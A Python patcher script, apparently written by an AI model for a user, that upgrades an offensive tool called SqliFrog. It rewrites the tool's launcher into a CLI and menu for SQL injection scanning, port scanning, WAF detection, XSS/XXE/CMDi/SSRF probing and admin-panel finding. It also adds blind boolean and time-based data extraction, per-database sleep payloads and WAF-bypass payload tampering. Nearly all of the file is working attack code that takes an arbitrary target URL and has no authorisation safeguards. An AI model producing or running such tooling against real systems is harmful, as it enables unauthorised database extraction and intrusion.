#!/usr/bin/env python3
"""
SqliFrog v1.5 patcher
Run this from the SqliFrog/ directory (where main.py lives).

Overwrites:
  main.py            (full rewrite -> CLI + interactive)
  core/blind.py      (full rewrite -> Unicode + session + per-DBMS time)
Patches in place:
  core/detector.py   (tamper hook + multi-DBMS time-based)
  core/config.py     (UNICODE_RANGE)
"""
import sys
from pathlib import Path

ROOT = Path.cwd()
if not (ROOT / "main.py").exists() or not (ROOT / "core").is_dir():
    print("[!] run this from the SqliFrog/ directory (main.py + core/ must exist)")
    sys.exit(1)

# ============================================================
# main.py — full rewrite with CLI + interactive
# ============================================================
MAIN_PY = '''# SqliFrog — CLI + interactive launcher (v1.5)
import argparse
import asyncio
import json as _json
import sys

from core.config import BANNER, DEFAULT_THREADS, DEFAULT_DELAY
from core.detector import Detector
from core.engine import AsyncEngine
from core.extractor import Extractor
from core.fingerprint import Fingerprinter
from core.injector import Injector
from core.reporter import Reporter
from core.style import ok, info, err, warn, hit, BOLD, CYAN, RESET
from core.utils import parse_post_data


def _ask(prompt, default=None):
    try:
        val = input(prompt)
    except (KeyboardInterrupt, EOFError):
        print("\\n[!] aborted")
        sys.exit(0)
    return val.strip() or default


def menu():
    print(BANNER)
    print(f"{BOLD}{CYAN}Select a feature:{RESET}")
    print("  [1] SQLi Scanner")
    print("  [2] Port Scanner (internal + external)")
    print("  [3] WAF / CDN / Firewall Detect")
    print("  [4] XSS / XXE / CMDi / SSRF Tester")
    print("  [5] Admin Panel Finder")
    print("  [0] Exit")
    return _ask("Feature > ")


def _coerce_threads(v):
    try:
        n = int(v)
        return n if n > 0 else DEFAULT_THREADS
    except (TypeError, ValueError):
        return DEFAULT_THREADS


def _coerce_delay(v):
    try:
        d = float(v)
        return d if d >= 0 else DEFAULT_DELAY
    except (TypeError, ValueError):
        return DEFAULT_DELAY


def _make_engine(method, data, cookie, proxy, ua, threads, delay, timeout):
    kw = dict(method=method, data=data, cookie=cookie,
              proxy=proxy, user_agent=ua, threads=threads, delay=delay)
    try:
        return AsyncEngine(timeout=timeout, **kw)
    except TypeError:
        return AsyncEngine(**kw)


async def run_sqli_core(cfg):
    url = cfg["url"]
    method = (cfg["method"] or "GET").upper()
    if method not in ("GET", "POST"):
        err(f"invalid method: {method}")
        return
    location = (cfg["location"] or "").lower() or None
    if location and location not in ("query", "form", "json", "cookie", "header"):
        err(f"invalid location: {location}")
        return
    param = cfg["param"]
    data_str = cfg["data"]
    cookie = cfg["cookie"]
    proxy = cfg["proxy"]
    ua = cfg["user_agent"]
    technique = (cfg["technique"] or "all").lower()
    if technique not in ("all", "union", "blind", "time", "error", "boolean"):
        err(f"invalid technique: {technique}")
        return
    debug = cfg["debug"]
    threads = _coerce_threads(cfg["threads"])
    delay = _coerce_delay(cfg["delay"])
    timeout = cfg.get("timeout") or 15
    dump = cfg["dump"]
    expr = cfg["expr"]
    output = cfg["output"]
    tamper_strategy = cfg.get("tamper")

    json_body = None
    if location == "json":
        try:
            json_body = _json.loads(data_str or "{}")
        except ValueError:
            err("invalid JSON body")
            return
        data = _json.dumps(json_body)
    else:
        data = parse_post_data(data_str)

    where = location or ("query" if method == "GET" else "form")
    if where == "header" and not param:
        param = "User-Agent"

    engine = _make_engine(method, data, cookie, proxy, ua, threads, delay, timeout)
    injector = Injector(url, data=data,
                        method=method, json_body=json_body, cookie=cookie,
                        headers={"User-Agent": ua})
    params = [param] if param else injector.params(where)
    if not params:
        err(f"no parameter found in {where}")
        return

    reporter = Reporter()
    try:
        await engine.start()
        samples, status = [], 0
        for _ in range(3):
            status, text, _ = await engine.request(url, data=data)
            samples.append(text)
        baseline = samples[0]
        if status == 0:
            err(f"target unreachable: {baseline}")
            return
        if not baseline.strip():
            warn("empty baseline response (0 bytes) - check URL/method/cookie/UA")
            return
        info(f"target     : {url}")
        info(f"location   : {where}, parameters: {', '.join(params)}")
        info(f"baseline   : {len(baseline)} bytes (3 samples)")
        if tamper_strategy:
            info(f"tamper     : {tamper_strategy}")

        found_any = False
        for param in params:
            detector = Detector(engine, injector, baseline, debug=debug,
                                baseline_samples=samples, baseline_status=status,
                                tamper_strategy=tamper_strategy)
            if not await detector.run(param, where, technique=technique):
                err(f"{param}: no injection detected")
                continue
            found_any = True
            ctx_name = detector.context.name if detector.context else "?"
            ok(f"{param}: injection found - {detector.technique}, context={ctx_name}")

            fingerprinter = Fingerprinter(engine, injector, baseline,
                                          context=detector.context)
            dbms = await fingerprinter.fingerprint(param, where)
            dbms_display = dbms or "unknown"
            ok(f"DBMS       : {dbms_display}")
            reporter.add(url, param, detector.technique, "DETECTED",
                         f"DBMS={dbms_display} context={ctx_name}")

            if technique in ("union", "all") and dbms:
                extractor = Extractor(engine, injector, baseline, dbms=dbms,
                                      context=detector.context)
                cols = await extractor.column_count(param, where)
                ok(f"columns    : {cols}")
                if cols:
                    visible = await extractor.union_markers(param, where, cols)
                    ok(f"visible    : {visible}")
                    reporter.add(url, param, "union", f"COLS={cols}",
                                 f"visible={visible}")

            if dump and dbms:
                from core.blind import BlindExtractor
                blind = BlindExtractor(engine, injector, baseline,
                                       technique=detector.technique, dbms=dbms,
                                       context=detector.context)
                info(f"blind extraction starting ({param})...")

                def _progress(partial):
                    sys.stdout.write(f"\\r  -> {partial}")
                    sys.stdout.flush()

                data_out = await blind.extract_string(param, where, expr,
                                                      progress=_progress)
                print()
                ok(f"extracted  : {data_out}")
                reporter.add(url, param, "blind", "EXTRACTED", data_out[:120])

        if found_any:
            print()
            print(reporter.table("SqliFrog Results"))
            save_target = output
            if not save_target and cfg.get("interactive"):
                save_target = _ask("Save report to file (.json/.html, blank = skip): ", None)
            if save_target:
                with open(save_target, "w", encoding="utf-8") as fh:
                    if save_target.lower().endswith((".html", ".htm")):
                        fh.write(reporter.dump_html())
                    else:
                        _json.dump(reporter.dump_json(), fh, indent=2)
                ok(f"report saved: {save_target}")
    finally:
        await engine.close()


async def run_sqli_interactive():
    url = _ask("Target URL: ")
    if not url:
        err("URL is required")
        return
    method = _ask("Method [GET/POST] (default GET): ", "GET").upper()
    if method not in ("GET", "POST"):
        err(f"invalid method: {method}")
        return
    location = _ask("Inject in [query/form/json/cookie/header] (blank = auto): ", None)
    if location:
        location = location.lower()
        if location not in ("query", "form", "json", "cookie", "header"):
            err(f"invalid location: {location}")
            return
    data_str = None
    if method == "POST" or location in ("form", "json"):
        label = 'JSON body: ' if location == "json" else "POST data (a=1&b=2): "
        data_str = _ask(label)
    param = _ask("Parameter (blank = test ALL parameters): ", None)
    cookie = _ask("Cookie (blank = none): ", None)
    proxy = _ask("Proxy (blank = none): ", None)
    ua = _ask("User-Agent (blank = default): ",
              "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36")
    technique = _ask("Technique [all/union/blind/time/error] (default all): ", "all").lower()
    if technique not in ("all", "union", "blind", "time", "error", "boolean"):
        err(f"invalid technique: {technique}")
        return
    debug = _ask("Debug output? [y/N]: ", "n").lower() == "y"
    threads = _ask("Threads (default 10): ", str(DEFAULT_THREADS))
    delay = _ask("Delay (default 0): ", str(DEFAULT_DELAY))
    dump = _ask("Blind dump? [y/N]: ", "n").lower() == "y"
    expr = _ask("Query expr (default SELECT database()): ", "SELECT database()")
    tamper = _ask("Tamper [none/case/whitespace] (default none): ", "none").lower()
    if tamper == "none":
        tamper = None
    elif tamper not in ("case", "whitespace"):
        err(f"invalid tamper: {tamper}")
        return

    cfg = {
        "url": url, "method": method, "location": location, "param": param,
        "data": data_str, "cookie": cookie, "proxy": proxy, "user_agent": ua,
        "technique": technique, "debug": debug,
        "threads": threads, "delay": delay, "timeout": 15,
        "dump": dump, "expr": expr, "output": None,
        "tamper": tamper, "interactive": True,
    }
    await run_sqli_core(cfg)


async def run_portscan():
    url = _ask("Target URL (e.g. http://example.com): ")
    if not url:
        err("URL is required")
        return
    extra = _ask("Extra ports (comma separated, blank = top only): ", "")
    extra_ports = [int(x) for x in extra.split(",")
                   if x.strip().isdigit() and 1 <= int(x) <= 65535] if extra else None
    from core.portscan import scan_ports
    await scan_ports(url, extra_ports=extra_ports)


async def run_waf():
    url = _ask("Target URL: ")
    if not url:
        err("URL is required")
        return
    ua = _ask("User-Agent (blank = default): ", None)
    from core.wafdetect import WafDetector
    det = WafDetector(url, user_agent=ua)
    info("probing WAF/CDN signatures ...")
    res = await det.detect()
    print(f"\\n{BOLD}WAF Result{RESET}")
    for k, v in res.items():
        if isinstance(v, list):
            print(f"  {k:<16}: {', '.join(v) if v else 'none'}")
        else:
            print(f"  {k:<16}: {v}")


async def run_xss_xxe():
    url = _ask("Target URL: ")
    if not url:
        err("URL is required")
        return
    param = _ask("Parameter (blank = auto from query): ", None)
    if not param:
        from core.utils import get_first_param
        param = get_first_param(url)
    if not param:
        err("no parameter - supply one")
        return
    try:
        from core.xss_xxe import XssXxeTester
    except ImportError:
        from core.xxs_xxe import XssXxeTester
    tester = XssXxeTester(url, param=param)
    info("running aggressive payload probes ...")
    findings = await tester.run(param)
    if not findings:
        warn("no findings")
    else:
        for kind, payload, st in findings:
            hit(f"{kind}: {payload[:60]} (HTTP {st})")


async def run_adminfinder():
    url = _ask("Target URL (base): ")
    if not url:
        err("URL is required")
        return
    from core.adminfinder import AdminFinder
    finder = AdminFinder(url)
    info("scanning admin paths ...")
    res = await finder.scan()
    if not res:
        err("no admin path found")
        return
    print()
    for u, st in res:
        hit(f"{st}  {u}")


async def main_loop():
    while True:
        choice = menu()
        if choice == "0":
            info("bye")
            return
        elif choice == "1":
            await run_sqli_interactive()
        elif choice == "2":
            await run_portscan()
        elif choice == "3":
            await run_waf()
        elif choice == "4":
            await run_xss_xxe()
        elif choice == "5":
            await run_adminfinder()
        else:
            warn("invalid feature")
        print()


def build_parser():
    p = argparse.ArgumentParser(
        prog="sqlifrog",
        description="SqliFrog v1.5 - SQLi scanner (CLI + interactive).",
        epilog="Run with no arguments or with -i to use the interactive menu.",
    )
    p.add_argument("-u", "--url", help="Target URL")
    p.add_argument("--method", default="GET", choices=["GET", "POST"])
    p.add_argument("--data", help="POST body (a=1&b=2) or JSON string")
    p.add_argument("--param", help="Parameter to test (default: all)")
    p.add_argument("--location",
                   choices=["query", "form", "json", "cookie", "header"])
    p.add_argument("--cookie")
    p.add_argument("--proxy")
    p.add_argument("--user-agent")
    p.add_argument("--technique", default="all",
                   choices=["all", "union", "blind", "time", "error", "boolean"])
    p.add_argument("--debug", action="store_true")
    p.add_argument("--threads", type=int, default=DEFAULT_THREADS)
    p.add_argument("--timeout", type=int, default=15)
    p.add_argument("--delay", type=float, default=DEFAULT_DELAY)
    p.add_argument("--dump", action="store_true", help="Blind-extract data")
    p.add_argument("--expr", default="SELECT database()",
                   help="SQL expression for blind dump")
    p.add_argument("--output", help="Report path (.json or .html)")
    p.add_argument("--tamper", choices=["case", "whitespace"],
                   help="WAF bypass payload transformation")
    p.add_argument("-i", "--interactive", action="store_true",
                   help="Force interactive menu")
    return p


def main():
    if len(sys.argv) == 1:
        try:
            asyncio.run(main_loop())
        except KeyboardInterrupt:
            print("\\n[!] interrupted")
        return

    parser = build_parser()
    args = parser.parse_args()

    if args.interactive:
        try:
            asyncio.run(main_loop())
        except KeyboardInterrupt:
            print("\\n[!] interrupted")
        return

    if not args.url:
        parser.error("--url is required (or run with -i for the menu)")

    cfg = {
        "url": args.url, "method": args.method, "location": args.location,
        "param": args.param, "data": args.data, "cookie": args.cookie,
        "proxy": args.proxy, "user_agent": args.user_agent,
        "technique": args.technique, "debug": args.debug,
        "threads": args.threads, "delay": args.delay, "timeout": args.timeout,
        "dump": args.dump, "expr": args.expr, "output": args.output,
        "tamper": args.tamper, "interactive": False,
    }
    try:
        asyncio.run(run_sqli_core(cfg))
    except KeyboardInterrupt:
        print("\\n[!] interrupted")


if __name__ == "__main__":
    main()
'''

# ============================================================
# core/blind.py — full rewrite: Unicode + resume + per-DBMS time
# ============================================================
BLIND_PY = '''# SqliFrog v1.5 - blind extraction
#  * Unicode support (ASCII fast-path, then full range if needed)
#  * session resume via JSON state file
#  * per-DBMS time-based using config.py "if" templates
#  * relative timing threshold against measured baseline latency
import json
import statistics
import time

from .config import DBMS_PAYLOADS
from .context import InjectionContext
from .injector import unpack
from .utils import similarity

try:
    from .config import UNICODE_RANGE
except ImportError:
    UNICODE_RANGE = (0, 0x10FFFF)


class BlindExtractor:
    def __init__(self, engine, injector, baseline_text,
                 technique="boolean", dbms="MySQL", context=None,
                 baseline_latency=None):
        self.engine = engine
        self.injector = injector
        self.baseline = baseline_text
        self.technique = technique
        self.dbms = dbms if dbms in DBMS_PAYLOADS else "MySQL"
        self.payloads = DBMS_PAYLOADS[self.dbms]
        self.context = context or InjectionContext("single_quote")
        self.baseline_latency = baseline_latency

    async def _send(self, param, payload, where):
        url, data, headers = unpack(self.injector.inject(param, payload, where))
        return await self.engine.request(url, data=data, headers=headers)

    def _original(self, param, where):
        getter = getattr(self.injector, "original", None)
        return getter(param, where) if getter else ""

    async def _is_true_boolean(self, param, where, condition):
        payload = self.context.condition(self._original(param, where), condition)
        status, text, _ = await self._send(param, payload, where)
        if status >= 500:
            return False
        return similarity(text, self.baseline) >= 0.95

    async def _is_true_time(self, param, where, condition, sleep_sec=3):
        if self.baseline_latency is None:
            times = []
            for _ in range(2):
                t0 = time.time()
                payload = self.context.condition(
                    self._original(param, where), "1=1")
                await self._send(param, payload, where)
                times.append(time.time() - t0)
            self.baseline_latency = statistics.median(times) if times else 0.5

        if_tpl = self.payloads.get("if", "")
        if not if_tpl:
            return await self._is_true_boolean(param, where, condition)
        try:
            if self.dbms in ("MySQL", "PostgreSQL"):
                sleep_cond = if_tpl.format(f"({condition})", sleep_sec)
            elif self.dbms == "SQLite":
                sleep_cond = if_tpl.format(f"({condition})")
            else:
                return await self._is_true_boolean(param, where, condition)
        except (KeyError, IndexError, ValueError):
            return await self._is_true_boolean(param, where, condition)

        payload = self.context.condition(
            self._original(param, where), sleep_cond)
        t0 = time.time()
        await self._send(param, payload, where)
        return (time.time() - t0) > self.baseline_latency + sleep_sec - 0.5

    async def _is_true(self, param, where, condition):
        if self.technique == "time":
            return await self._is_true_time(param, where, condition)
        return await self._is_true_boolean(param, where, condition)

    async def extract_length(self, param, where, query, max_len=512):
        lo, hi = 0, max_len
        length_fn = "LEN" if self.dbms == "MSSQL" else "LENGTH"
        while lo < hi:
            mid = (lo + hi) // 2
            if await self._is_true(param, where,
                                   f"{length_fn}(({query}))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        return lo

    async def extract_char(self, param, where, query, pos):
        ascii_expr = self.payloads["ascii"].format(query, pos)
        is_ascii = not await self._is_true(param, where,
                                           f"{ascii_expr}>126")
        if is_ascii:
            lo, hi = 32, 126
        else:
            lo = 127
            if not await self._is_true(param, where,
                                       f"{ascii_expr}>65535"):
                hi = 65535
            else:
                hi = UNICODE_RANGE[1]
        while lo < hi:
            mid = (lo + hi) // 2
            if await self._is_true(param, where, f"{ascii_expr}>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        try:
            return chr(lo)
        except ValueError:
            return "?"

    def save_state(self, path, query, length, pos, result):
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"query": query, "length": length,
                       "pos": pos, "result": result},
                      f, ensure_ascii=False, indent=2)

    @staticmethod
    def load_state(path):
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)

    async def extract_string(self, param, where, query, max_len=64,
                             progress=None, state_file=None, resume=False):
        length = None
        result = ""
        start_pos = 1
        if resume and state_file:
            try:
                state = self.load_state(state_file)
                length = state["length"]
                result = state["result"]
                start_pos = state["pos"] + 1
                query = state["query"]
            except (FileNotFoundError, KeyError, ValueError):
                pass
        if length is None:
            length = await self.extract_length(param, where, query,
                                               max_len=max_len)
        for pos in range(start_pos, length + 1):
            result += await self.extract_char(param, where, query, pos)
            if progress:
                progress(result)
            if state_file:
                self.save_state(state_file, query, length, pos, result)
        return result
'''

# ============================================================
# core/detector.py — surgical patches
# ============================================================
def patch_detector():
    path = ROOT / "core" / "detector.py"
    src = path.read_text(encoding="utf-8")
    changes = []

    # 1. add tamper import (only if missing)
    if "from .tamper import" not in src and "import tamper" not in src:
        src = src.replace(
            "from .context import contexts_for",
            "from .context import contexts_for\nfrom .tamper import Tamper",
            1,
        )
        changes.append("imported Tamper")

    # 2. add tamper_strategy to __init__ signature
    old_init_sig = (
        "    def __init__(self, engine, injector, baseline_text, debug=False,\n"
        "                 baseline_samples=None, baseline_status=200):"
    )
    new_init_sig = (
        "    def __init__(self, engine, injector, baseline_text, debug=False,\n"
        "                 baseline_samples=None, baseline_status=200,\n"
        "                 tamper_strategy=None):"
    )
    if old_init_sig in src:
        src = src.replace(old_init_sig, new_init_sig, 1)
        src = src.replace(
            "        self.baseline_status = baseline_status",
            "        self.baseline_status = baseline_status\n"
            "        self.tamper_strategy = tamper_strategy\n"
            "        self.detected_dbms = None\n"
            "        self._tamper = Tamper() if tamper_strategy else None",
            1,
        )
        changes.append("init: tamper_strategy + detected_dbms")

    # 3. apply tamper inside _send_payload
    old_send = (
        "    async def _send_payload(self, param, payload, where):\n"
        "        url, data, headers = unpack(self.injector.inject(param, payload, where))"
    )
    new_send = (
        "    async def _send_payload(self, param, payload, where):\n"
        "        if self._tamper and self.tamper_strategy:\n"
        "            try:\n"
        "                if hasattr(self._tamper, 'apply'):\n"
        "                    payload = self._tamper.apply(payload, self.tamper_strategy)\n"
        "                elif hasattr(self._tamper, self.tamper_strategy):\n"
        "                    payload = getattr(self._tamper, self.tamper_strategy)(payload)\n"
        "            except Exception:\n"
        "                pass\n"
        "        url, data, headers = unpack(self.injector.inject(param, payload, where))"
    )
    if old_send in src:
        src = src.replace(old_send, new_send, 1)
        changes.append("_send_payload: tamper hook")

    # 4. replace detect_time with multi-DBMS version
    old_time = '''    async def detect_time(self, param: str, where: str, sleep_sec: int = 3) -> bool:
        if not self.baseline:
            return False
        original = self._original(param, where)
        # Baseline latency: plain original value, twice, median.
        base_times = [await self._timed(param, where, original) for _ in range(2)]
        base = statistics.median(base_times)
        self._dbg(f"baseline latency median={base:.2f}s")
        for ctx in contexts_for(original):
            payload = ctx.condition(original, f"SLEEP({sleep_sec})")
            times = [await self._timed(param, where, payload) for _ in range(2)]
            med = statistics.median(times)
            self._dbg(f"[{ctx.name}] sleep latency median={med:.2f}s")
            if med > base + sleep_sec - 0.5:
                self.technique, self.context = "time", ctx
                return True
            # A context that does not sleep at all will not start sleeping;
            # but a syntax error is fast too, so keep trying other contexts
            # only while responses stay near baseline speed.
            if med > base + 1.0:
                break
        return False'''

    new_time = '''    async def detect_time(self, param: str, where: str,
                          sleep_sec: int = 3, dbms: str = None) -> bool:
        from .config import DBMS_PAYLOADS
        if not self.baseline:
            return False
        original = self._original(param, where)
        base_times = [await self._timed(param, where, original) for _ in range(2)]
        base = statistics.median(base_times)
        self._dbg(f"baseline latency median={base:.2f}s")
        order = [dbms] if dbms else ["MySQL", "PostgreSQL", "SQLite", "MSSQL"]
        for dbms_name in order:
            if dbms_name not in DBMS_PAYLOADS:
                continue
            if_tpl = DBMS_PAYLOADS[dbms_name].get("if", "")
            if not if_tpl:
                continue
            for ctx in contexts_for(original):
                try:
                    if dbms_name in ("MySQL", "PostgreSQL"):
                        expr = if_tpl.format("1=1", sleep_sec)
                    elif dbms_name == "SQLite":
                        expr = if_tpl.format("1=1")
                    else:
                        continue
                    payload = ctx.condition(original, expr)
                except (KeyError, IndexError, ValueError):
                    continue
                times = [await self._timed(param, where, payload) for _ in range(2)]
                med = statistics.median(times)
                self._dbg(f"[{ctx.name}/{dbms_name}] sleep median={med:.2f}s")
                if med > base + sleep_sec - 0.5:
                    self.technique, self.context = "time", ctx
                    self.detected_dbms = dbms_name
                    return True
        return False'''

    if old_time in src:
        src = src.replace(old_time, new_time, 1)
        changes.append("detect_time: multi-DBMS")
    else:
        changes.append("detect_time: SKIPPED (pattern mismatch)")

    path.write_text(src, encoding="utf-8")
    return changes


# ============================================================
# core/config.py — add UNICODE_RANGE
# ============================================================
def patch_config():
    path = ROOT / "core" / "config.py"
    src = path.read_text(encoding="utf-8")
    changes = []
    if "UNICODE_RANGE" not in src:
        if not src.endswith("\n"):
            src += "\n"
        src += "\nUNICODE_RANGE = (0, 0x10FFFF)\n"
        changes.append("added UNICODE_RANGE")
    path.write_text(src, encoding="utf-8")
    return changes


# ============================================================
# Apply
# ============================================================
def main():
    print("SqliFrog v1.5 patcher — root:", ROOT)
    print()

    (ROOT / "main.py").write_text(MAIN_PY, encoding="utf-8")
    print("[+] main.py                 overwritten (CLI + interactive)")

    (ROOT / "core" / "blind.py").write_text(BLIND_PY, encoding="utf-8")
    print("[+] core/blind.py           overwritten (Unicode + resume + per-DBMS time)")

    try:
        for msg in patch_detector():
            print(f"[+] core/detector.py        {msg}")
    except Exception as e:
        print(f"[!] core/detector.py        patch failed: {e}")

    try:
        for msg in patch_config():
            print(f"[+] core/config.py          {msg}")
    except Exception as e:
        print(f"[!] core/config.py          patch failed: {e}")

    print()
    print("Done. Try:")
    print("  python main.py -i")
    print("  python main.py -u 'http://target/?id=1' --param id --output report.json")
    print("  python main.py -u 'http://target/?id=1' --param id --dump --expr 'SELECT database()'")
    print("  python main.py -u 'http://target/?id=1' --param id --tamper case")
    print()
    print("If detector.py patch reported SKIPPED, paste the file and I will redo it.")


if __name__ == "__main__":
    main()
